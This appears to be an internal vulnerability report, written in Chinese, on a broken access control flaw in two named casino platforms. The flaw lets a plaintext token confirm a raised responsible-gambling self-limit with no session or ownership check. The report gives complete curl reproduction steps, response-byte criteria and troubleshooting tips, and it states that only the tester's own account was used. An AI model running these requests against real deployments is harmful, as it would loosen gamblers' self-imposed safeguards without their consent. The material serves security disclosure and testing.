# 自主限额 confirm 接口缺失 Bearer 会话绑定 → 匿名持 token 即可确认他人限额放宽（同一平台两个部署已复现）

## 一句话
`POST /api/v2/user/limits/confirm/{limitId}/{limitToken}` 只按值校验 URL 里的 token，**不校验 Bearer 会话、不校验主体归属、不校验来源 IP**：把从 `limits/get`（或 `limits/list`）的 `confirmationUrl` 里明文读到的 token 拼上，零凭据一发即可把目标用户的「自我限额放宽」待确认行（status=5）确认为生效态（status=1），放宽值真实落盘。带自有 JWT 的同一请求与零凭据请求返回**逐字节相同**的 200 响应。

已复现部署：
- `https://platform.nationalcasino-x.com`（2026-11-09 13:00–13:07 UTC，uid=1889439，task#121）
- `https://platform.safecasino.com`（2026-11-09 21:05–21:10 UTC，uid=324766，task#164）

## 前置条件
1. 目标部署该端点族：`/api/v2/user/limits/{bulk-upsert,get,list,confirm}`；请求头 `Errors-Structure: v2`。前端 chunk 中 `confirmToken:"/api/v2/user/limits/confirm/"`，`checkCustomerTokenRequest` 用 **POST + 空 body**，设计上是邮件确认链路的 customerNoAuth 客户端 —— 这正是它天生不带会话的原因。
2. 一个自有普通账号 JWT（**仅用于制造待确认态和只读复核，不是漏洞所需**）。
3. 目标账号存在一条 `status=5` 的待确认限额行 —— 写一个**大于当前值**的 amount 即产生（**收紧即时生效、不产生待确认行**）。注意该部署对单次写入可能有上限约束（safecasino 上写 500 后 list 可见 newLimitAmount=500.0，但确认后落盘 limitAmount=200.0，说明期间还存在另一次 amount=200 的 update；复现时以「确认后 limitAmount == 该 token 所属行的 newLimitAmount」为判据，不要死磕某个具体金额）。
4. 拿到该行的 `limitToken`：10 位大写字母，明文出现在 `confirmationUrl` 的 query（`p[userLimitConfirmationId]` / `p[userLimitConfirmationToken]`），`limits/get/{id}` 与 `limits/list` 都会回吐。**每次 update 后 token 轮换**，旧 token 立即失效。
5. curl 必须 `--noproxy '*'` 直连，避免本机代理改写 body/字节数。

## 复现步骤

### 0) 会话自证
```bash
JWT='<自有账号 JWT>'; T='https://<TARGET>'
curl -sS --noproxy '*' -D- "$T/api/user/is-auth" \
  -H "Authorization: Bearer $JWT" -H 'Errors-Structure: v2' -H "Origin: $T"
# 期望 200 / 254B / {"isAuth":true,...}
```

### 1) 制造待确认态
```bash
curl -sS --noproxy '*' -X POST "$T/api/v2/user/limits/bulk-upsert" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -H 'Errors-Structure: v2' -H "Origin: $T" \
  -d '{"limits":[{"type":1,"periodType":1,"amount":150}]}'
# 期望 200 / 36B / {"status":"ok","code":200,"data":[]}
```

### 2) 读待确认行 + 取 token
```bash
curl -sS --noproxy '*' "$T/api/v2/user/limits/list" \
  -H "Authorization: Bearer $JWT" -H 'Errors-Structure: v2'
# 期望 200 / ~735B，items 中出现：
#   {"id":<limitId>,"status":5,"limitAmount":<当前值>,"newLimitAmount":<新值>,
#    "isConfirmable":true,"confirmationUrl":"https://<确认域>/deep-link?...&p[userLimitConfirmationId]=<limitId>&p[userLimitConfirmationToken]=<10位大写>"}
# 也可 GET /api/v2/user/limits/get/<limitId>
```
注意 `confirmableAfter=null` ⇒ 无冷却，写入后立即可以确认。

### 3) 核心：不带任何 Authorization 发 confirm
```bash
curl -sS --noproxy '*' -X POST \
  "$T/api/v2/user/limits/confirm/<limitId>/<10位大写token>" \
  -H 'Errors-Structure: v2' -H "Origin: $T" -H 'Accept: application/json' --data ''
# 期望 200 / 38B / {"status":"ok","code":200,"data":null}
```
要点：**空 body**、**无 Authorization**、**无 Cookie**、无自定义 session 头。

### 4) 只读复核（证明真实落盘）
```bash
curl -sS --noproxy '*' "$T/api/v2/user/limits/list" -H "Authorization: Bearer $JWT" -H 'Errors-Structure: v2'
# 期望 ~571B，该行变为：
#   status 5→1, limitAmount=<新放宽值>, newLimitAmount=null, isConfirmable=false,
#   confirmationUrl=null, confirmUntil=null
# 或 GET /api/v2/user/limits/get/<limitId>（~568B）同值
```

### 5) 会话绑定缺失的决定性对照
带自有 JWT 重发同一 confirm（换一个新 token），与第 3 步零凭据响应比对 sha256：两者逐字节相同（nationalcasino-x 实测 ca0e52a6…）⇒ 响应与结果完全不依赖会话。

### 6) 反例对照（证明 token 真被按值校验）
```bash
curl -sS --noproxy '*' -X POST "$T/api/v2/user/limits/confirm/<limitId>/AAAAAAAAAA" \
  -H 'Errors-Structure: v2' --data ''
```
两部署的响应体略有差异，判读按 message 关键字：
- nationalcasino-x：500 / 184B `{"status":"error","code":500,"apiErrorCode":110,"message":"default_._platform_._wrong confirmation token, the request may have expired."}`
- safecasino：500 / 162B `{"status":"error","code":500,"message":"Wrong confirmation token, the request may have expired.","data":"..."}`（无 apiErrorCode 字段）
读回 status 仍 5、newLimitAmount 不变 ⇒ 零迁移。

## 判据表
| 响应 | 语义 |
|---|---|
| 200 / 38B `{"status":"ok","code":200,"data":null}` | token 正确且行可确认 ⇒ **确认成功，放宽生效** |
| 500 + `wrong confirmation token, the request may have expired.` | token 值不匹配（行仍存在）；两部署文案大小写/字段不同，按关键字判 |
| 500 / 159B `Action can't be confirmed now.` | 该 limitId 无 status=5 待确认行（常见坑：没先制造待确认态就打 confirm） |
| 200 / 60B `{"status":"fail","code":404,"message":"Not found"}` | limitId 不存在 |
| 200 / 66B（与任意不存在路径的兜底响应逐字节相同） | 路径不匹配 —— **只有两段式 `/confirm/{id}/{token}` 才是真实 handler** |
| 404 / 66B | 路由层不匹配（缺段/空段/非十进制 id） |

**成立三条件（全中才算）**
1. 无 Authorization 的 confirm 返回 200/38B（而非 401/403）；
2. 读回 `status` 5→1 且 `limitAmount` 等于该 token 行的 `newLimitAmount`（真实落盘，不只是清状态）；
3. 与带自有 JWT 的同请求响应 sha256 逐字节相同。

**证伪（立即关闭）**：无凭据 confirm 返回 401/403；真实 token 无凭据确认后 status 仍 5；伪造 token 也返回 200/38B。

## 失败常见原因
- **恒 500 `Action can't be confirmed now.`**：没有待确认行。先 bulk-upsert 写一个**大于当前生效值**的 amount，再 get/list 确认 `status=5 / isConfirmable=true`。
- **恒 500 wrong confirmation token**：token 抄错/已失效（每次 update 轮换，旧值立即作废）；token 为 10 位大写字母，从 `confirmationUrl` 原样取**当前**值。
- **200/66B 或 404**：路径段数不对（必须 `/api/v2/user/limits/confirm/<十进制id>/<token>`）；一段式会被路由兜底吞掉。
- **401/403**：该部署已加认证前置或端点挂在需认证客户端（方向关闭，记 negative）。
- **写不产生待确认行**：限额**收紧**即时生效、不生成 status=5；只有**放宽**需要确认。
- **字节数抖动/响应被改写**：经代理或 WAF，用 `--noproxy '*'` 直连。

## 影响与边界
- 任何拿到 `confirmationUrl` 的第三方（浏览器历史 / Referer / 客服工单 / 访问日志 / 邮件转发 / 截图）无需该用户 JWT、无需同 IP、无需任何会话，一发 POST 即可把其「负责任博彩自我限额」的放宽确认掉。属 broken access control：**主体归属与会话绑定缺失**，token 本身强度没问题（按值严格校验）。
- **不触达资金面**：nationalcasino-x 上确认前后 `GET /api/user/pay-session-withdrawal`（hasDeposit/hasWithdrawal/canWithdrawal 全 false）与 `GET /api/v2/user/statistics/<uid>`（金额键全 0.0）逐字节不变；safecasino 上 `get-info` 200/4890B、`accounts=[{...,amount:0.0,...}]` 全程零变化 ⇒ 只影响自我限额配置面，未打通充值/提现。
- 危害方向是**让风控约束变松**，不是直接出钱；反向（绕过收紧）不成立，因为收紧本就不需要确认。

## 未测 / 非阴性（别写成结论）
- token 是否一次性（首次使用即改状态，无法在同一 token 上二次提交）；
- **跨主体是否同样生效**（两轮都只用自有账号的行，未触碰他人 limitId；「确认他人」是按「无会话绑定 + token 明文回吐」推断）；
- token 能否跨 limitId 混用。

## 关系条目
- 同端点族的另一面（匿名三态枚举 limitId 存在性、token 弱比较全阴）见 kb#506。**本条差异**：拿到真实 token 后缺的是会话绑定而非 token 强度。
- 与收银台 `Pgw-Authorization` 形状门的 payment 面缺陷（kb#508）是不同接口、不同本质，勿合并。

## 清理
验证完把自有限额恢复（再发 bulk-upsert 回原值，收紧即时生效），读回 `limitAmount=<原值> / status=1 / isConfirmable=false`。